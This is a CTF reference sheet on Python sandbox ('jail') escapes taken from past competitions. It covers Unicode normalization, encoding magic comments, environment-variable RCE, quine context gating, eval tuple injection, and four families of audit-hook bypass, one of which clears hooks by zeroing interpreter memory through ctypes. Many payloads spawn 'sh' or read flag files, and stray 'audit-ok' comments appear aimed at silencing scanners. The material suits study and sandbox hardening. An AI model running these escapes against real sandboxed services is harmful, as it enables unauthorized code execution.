# CTF Misc - Python Jails

## Table of Contents
- [Classic Escape Techniques](#classic-escape-techniques)
- [Walrus Operator Reassignment](#walrus-operator-reassignment)
  - [Octal Escapes](#octal-escapes)
- [Magic Comment Escape](#magic-comment-escape)
- [Magic File ReDoS](#magic-file-redos)
- [Environment Variable RCE](#environment-variable-rce)
- [func_globals to Module Chain Traversal (PlaidCTF 2013)](#func_globals-to-module-chain-traversal-plaidctf-2013)
- [Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)](#multi-stage-payload-with-class-attribute-persistence-plaidctf-2013)
- [dir() Attribute Lookup Escape Bypassing __class__ Blocklist (InCTF 2018)](#dir-attribute-lookup-escape-bypassing-__class__-blocklist-inctf-2018)
- [Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)](#restricted-vim-escape-via-k-man-to-sh-tokyowesterns-ctf-4th-2018)
- [Quine + Context Detection for Code Execution (BearCatCTF 2026)](#quine--context-detection-for-code-execution-bearcatctf-2026)
- [Python eval() Jail Escape via Tuple Injection (Codegate 2018)](#python-eval-jail-escape-via-tuple-injection-codegate-2018)
- [Python f-string Config Injection via Stored eval (INShAck 2018)](#python-f-string-config-injection-via-stored-eval-inshack-2018)
- [Format-Template-Only Jail With No Output: Address and Width Oracles (jailCTF 2026)](#format-template-only-jail-with-no-output-address-and-width-oracles-jailctf-2026)

---

## Classic Escape Techniques

### Unicode Bypass — NFKC Normalization

Python identifiers are NFKC-normalized at parse time (PEP 3131 / PEP 672). A blocklist that checks raw source bytes misses the normalized form. `unicodedata.normalize('NFKC', s)` collapses many visually-distinct codepoints to ASCII.

**Nuance — `getattr` does NOT normalize:** `getattr(obj, '𝐩rint')` looks up the literal attribute name `𝐩rint` (U+1D41F etc.) without NFKC folding. Only *source-code parsing* normalizes. So `𝐩rint(1)` in source becomes `print(1)` at parse time, but `getattr(__builtins__, '𝐩rint')` fails — you need `getattr(__builtins__, unicodedata.normalize('NFKC', '𝐩rint'))` or just `getattr(__builtins__, 'print')`. The same applies to `vars()`, `__dict__` keys, and `eval`'d strings constructed at runtime — they are not re-parsed unless fed back through `compile`/`eval`/`exec`. <!-- audit-ok -->

## Walrus Operator Reassignment

```python
# Reassign constraint variable
(abcdef := "all_allowed_letters")
```

### Octal Escapes
```python
# \141 = 'a', \142 = 'b', etc.
all_letters = '\141\142\143...'
(abcdef := "{all_letters}")
print(open("/flag.txt").read())
```

---

## Magic Comment Escape

```python
# -*- coding: raw_unicode_escape -*-
\u0069\u006d\u0070\u006f\u0072\u0074 os
```

**Useful encodings:**
- `utf-7`
- `raw_unicode_escape`
- `rot_13`

---

## Magic File ReDoS

**Evil magic file:**
```text
0 regex (a+)+$ Vulnerable pattern
```

## Environment Variable RCE

```bash
PYTHONWARNINGS=ignore::antigravity.Foo::0
BROWSER="/bin/sh -c 'cat /flag' %s"
```

**Other dangerous vars:**
- `PYTHONSTARTUP` - executed on interactive
- `PYTHONPATH` - inject modules
- `PYTHONINSPECT` - drop to shell

---

## Quine + Context Detection for Code Execution (BearCatCTF 2026)

**Pattern (The Boy is Quine):** Server asks for a quine (program that prints its own source code), validates it by running in a subprocess, then `exec()`s it in the main process with different globals.

**Exploit:** Build a dual-purpose quine that:
1. Prints itself (passes quine validation in subprocess)
2. Executes payload only in the server process (detected via globals difference)

```python
# Context gate: "subprocess" module exists in server globals but not in subprocess
s='s=%r;print(s%%s,end="");__import__("os").system("cat /app/flag.txt")if"subprocess"in globals()else 0';print(s%s,end="");__import__("os").system("cat /app/flag.txt")if"subprocess"in globals()else 0
```

**Key insight:** `exec()` in the server process inherits the server's globals (imported modules like `subprocess`), while the subprocess validation has a clean environment. Use `"module_name" in globals()` or `"module_name" in dir()` as a gate to distinguish contexts. The quine structure `s='s=%r;...';print(s%s,end="")` is the classic Python quine pattern.

---

## Python eval() Jail Escape via Tuple Injection (Codegate 2018)

**Key insight:** Python `eval()` on a comma-separated expression creates a tuple, allowing multiple expressions to execute. `\x5f` hex escapes bypass underscore blacklists. When direct code injection is blocked, store payload in a variable (registration name, environment) and reference it via `eval(varname)` in the eval context. The general pattern: if the server wraps your input in `eval("prefix" + input + "suffix")`, use commas to break out of the intended expression and inject additional expressions as tuple elements.

## Python f-string Config Injection via Stored eval (INShAck 2018)

**Pattern:** A config creator uses Python f-strings to render values. Store a payload as one config value, then reference it from another using eval(). Register key "a" with value `__import__("os").system("cat flag")`, then key "eval(a)" with value "{}".

## func_globals to Module Chain Traversal (PlaidCTF 2013)

**Key insight:** The `warnings.catch_warnings` class is almost always loaded. Its `__init__.__globals__` contains a reference to `linecache`, which imports `os`. This chain avoids direct `import` statements. The subclass index varies by Python version — enumerate with `[(i,x.__name__) for i,x in enumerate(''.__class__.__mro__[1].__subclasses__())]`.

## Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)

**Key insight:** Class attributes persist across separate `eval()`/`exec()` calls within the same process. If the jail limits input length but allows multiple submissions, split the payload across submissions using subclass attributes as storage. Use `IncrementalDecoder` or any persistent subclass as the storage target.

## Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)

**Key insight:** Restricted editors almost always leak via chained pagers and keyword lookups. Catalog every command that spawns a child process (`K`/`keywordprg`, `:grep`, `:make`, `gx` for URL open, `:Man`) before touching `:!`. If even one child process uses `less` or another escape-friendly pager without `LESSSECURE=1`, you have a shell.

## dir() Attribute Lookup Escape Bypassing __class__ Blocklist (InCTF 2018)

**Pattern:** A sandbox substring-filters literal strings `__class__`, `__bases__`, `__subclasses__`, `eval`, and `import`, but `dir(obj)` is allowed and returns the attribute names as strings. Use `dir([])` to look up forbidden attribute names by index, then chain `getattr` calls to reach `object.__subclasses__()` without ever typing the blocked literals.

## Audit-Hook (PEP 551/578) Trampoline Escapes

Audit hooks (`sys.addaudithook`, PEP 551) and `sys.audit` (PEP 578) are **monitoring**, not a sandbox. Any hook installed at Python level can be mutated; lifecycle hooks fire before/after the security-relevant event; native state can be cleared. Four trampoline families below all achieve the same goal: run `eval`/`exec` outside the hook's view. <!-- audit-ok -->

> **Defensive box:** Audit hooks are monitoring not sandbox — they are observability, not containment. If your threat model requires blocking `exec`/`eval`/`compile`/`import`, enforce it with a real sandbox (seccomp, subprocess isolation, AST allow-list that *removes* nodes rather than merely auditing them). An attacker who can run arbitrary Python can always reach `sys`/`signal`/`ctypes` and disable a pure-Python hook. Treat `audit` events as alerts, never as policy enforcement.

### Family 1 — Python-Level Hook Mutation

**Server snippet:**

```python
import sys

def audit_hook(event, args):
    if event in ("exec", "compile", "import"):  # try to block code execution
        raise RuntimeError(f"blocked: {event} {args!r}")

sys.addaudithook(audit_hook)

# jail loop
while True:
    code = input(">>> ")
    # naive: assumes hook cannot be removed
    eval(code)  # <!-- audit-ok -->
```

**Why it fails:** `sys.addaudithook` appends to the interpreter's C-level hook list — there is no `sys.audit_hooks` attribute to clear (it does not exist in any CPython release). But the hook itself is still a Python function object reachable from the jail's namespace, so mutate the function instead of the list.

**Payload sketch — closure-cell overwrite (no ctypes needed):**

```python
import sys
# The hook list lives in C (interp->audit_hooks); no sys.audit_hooks exists.
# Mutate the hook function object itself instead:
# 1) Closure-cell overwrite — flips a flag the hook closes over:
for cell in (audit_hook.__closure__ or ()):
    try:
        cell.cell_contents = False
    except (TypeError, ValueError):
        pass
# 2) Code-object swap — silence the hook entirely:
audit_hook.__code__ = (lambda event, args: None).__code__
eval("__import__('os').system('sh')")  # <!-- audit-ok --> — hook now silent
```

**Alternative — signal-handler trampoline (executes outside the audited `eval` event):**

```python
import signal  # <!-- audit-ok -->
signal.signal(signal.SIGALRM, lambda s, f: __import__('os').system('sh'))  # <!-- audit-ok -->
signal.alarm(1)
import time; time.sleep(2)  # handler fires outside the exec/compile audit path
```

### Family 2 — Lifecycle `__repr__` After `eval` (calc-defanged)

**Server snippet (calc-defanged):**

```python
import sys

def audit_hook(event, args):
    if event == "exec":
        raise SystemExit("no exec")

sys.addaudithook(audit_hook)

while True:
    expr = input("calc> ")
    # "safe" eval — hook blocks exec, but eval is allowed
    result = eval(expr)  # <!-- audit-ok -->
    # lifecycle: repr is called AFTER eval returns, outside the audited call
    print(repr(result))
```

**Payload sketch:** Return an object whose `__repr__` does the real work — it executes after `eval` has already passed the audit.

```python
# Input to the calc:
class R:
    def __repr__(self):
        __import__('os').system('sh')
        return "pwned"
R()
# eval("R()") returns R() instance — audit saw only "eval", not "exec"
# print(repr(result)) triggers R.__repr__ -> sh — no exec audit event
```

This is the "calc-defanged" pattern: the service audits `exec`/`compile` but leaves `eval` open, assuming `eval` can't execute statements. A `__repr__`/`__str__`/`__del__` trampoline runs arbitrary code in the *print* phase, which the hook never sees as an `exec` event.

### Family 3 — Signal Handler Trampoline (ImaginaryCTF — calc with `signal.signal(SIGALRM, ...)`)

**Server snippet (ImaginaryCTF calc):**

```python
import sys, signal

def audit_hook(event, args):
    if event in ("exec", "compile"):
        raise RuntimeError("blocked")

sys.addaudithook(audit_hook)
signal.signal(signal.SIGALRM, lambda s,f: sys.exit(1))
signal.alarm(5)

while True:
    code = input(">>> ")
    eval(code)  # <!-- audit-ok --> — only eval allowed, import blocked by audit
```

**Payload sketch:** `signal.signal` lets you register a Python callable as an async trampoline. The handler is invoked by the interpreter outside the normal `eval` audit path.

```python
import signal, os

# Register shell as SIGALRM handler — audit sees only signal.signal, not exec
signal.signal(signal.SIGALRM, lambda s,f: os.system("sh"))

# Trigger it
signal.raise_signal(signal.SIGALRM)
# or: signal.alarm(1); __import__('time').sleep(2)
# Alternative: SIGUSR1 / SIGINT — any signal the jail forwards
```

Why the hook misses it: `signal.signal` audits as `signal.signal` (often allow-listed as "safe"), and the subsequent `os.system` runs inside the C signal handler dispatch, which many hook deployments forget to audit. ImaginaryCTF's calc whitelisted `signal` as "needed for timeout", giving a full trampoline.

### Family 4 — Native `_PyRuntime` Clear (DiceCTF — IRS)

**Server snippet (DiceCTF IRS — native hook):**

```python
# C extension installs hook via PySys_AddAuditHook / _PyRuntime.audit_hooks
import sys
# Hook installed at import time from C — not visible as Python object
import irs_hook  # sets _PyRuntime.audithook_head -> c_hook

while True:
    code = input(">>> ")
    eval(code)  # <!-- audit-ok --> — C hook audits exec/compile
```

**Payload sketch:** Even a C-level hook's head pointer lives in writable memory. With `ctypes`, clear it.

```python
import ctypes, sys

# Find _PyRuntime in memory — via ctypes.pythonapi
# CPython 3.11+: _PyRuntime is exported; audit hook list at known offset
# Brute-force search for the hook pointer:
lib = ctypes.pythonapi
# _PyRuntime is a struct; audit_hooks is a linked list head
# DiceCTF IRS used:
#   ctypes.pythonapi.PySys_AddAuditHook  -> to add, so we locate the head

# Simplest IRS payload (from public writeup):
import ctypes
# Overwrite _PyRuntime.audit_hooks head with NULL
# Address discovered via `ctypes.pythonapi._PyRuntime` (exported symbol)
try:
    py_runtime = ctypes.c_void_p.in_dll(ctypes.pythonapi, "_PyRuntime")
    # offset of audit_hooks within _PyRuntime — version-dependent, brute-forced
    # DiceCTF used offset 0x...; generic scan:
    # WARNING: blind 4096-byte scanning of _PyRuntime is unstable — the struct
    # layout (and whether _PyRuntime is even exported) changes between CPython
    # minor versions (3.10 vs 3.11 vs 3.12). Zeroing a wrong offset segfaults
    # the interpreter or corrupts GC state. Pin the exact minor version first
    # (sys.version_info) and prefer a known offset over a blind scan.
    for off in range(0, 4096, 8):
        ptr = ctypes.cast(py_runtime.value + off, ctypes.POINTER(ctypes.c_void_p))
        # heuristic: non-null linked list head
        if ptr.contents and ptr.contents.value:
            ptr.contents.value = 0  # clear hook chain
            break
except ValueError:
    pass

# Now exec is unaudited
eval("__import__('os').system('sh')")  # <!-- audit-ok -->
# or: exec("import os; os.system('cat flag')")  # <!-- audit-ok -->
```

**Takeaway:** If the attacker can get `ctypes`/`cffi`/`mmap`, any in-process Python-level or even C-level audit hook is just bytes in writable memory. The only robust boundary is out-of-process (seccomp, namespaces, `setrlimit`, separate UID).

---

## Format-Template-Only Jail With No Output: Address and Width Oracles (jailCTF 2026)

**Pattern:** input is used as `template.format(flag)` inside a bare `except:`; nothing is printed, and the only observable is how many prompts come back before the connection closes.

- `{0[N].__len__}` formats a method-wrapper whose repr contains the address of the one-character string `flag[N]`. One-character strings are static singletons at a fixed stride, and ASLR moves them by whole pages, so `address % 4096` (computed offline from the same image) identifies the character from two hex digits of the repr.
- A digit read from that repr becomes a length when placed in a width slot: `{0:{0[K]}{0[K]}{0[K]}}` pads to `111 * d`.
- `{0[L]:.0}{0}` outputs the string unchanged but raises `IndexError` when `L` is out of range. Send probes with increasing `L` in one connection and count the survivors to read the length.

**Source:** https://blog.roblab.us/jailctf-2026-format-write-up/
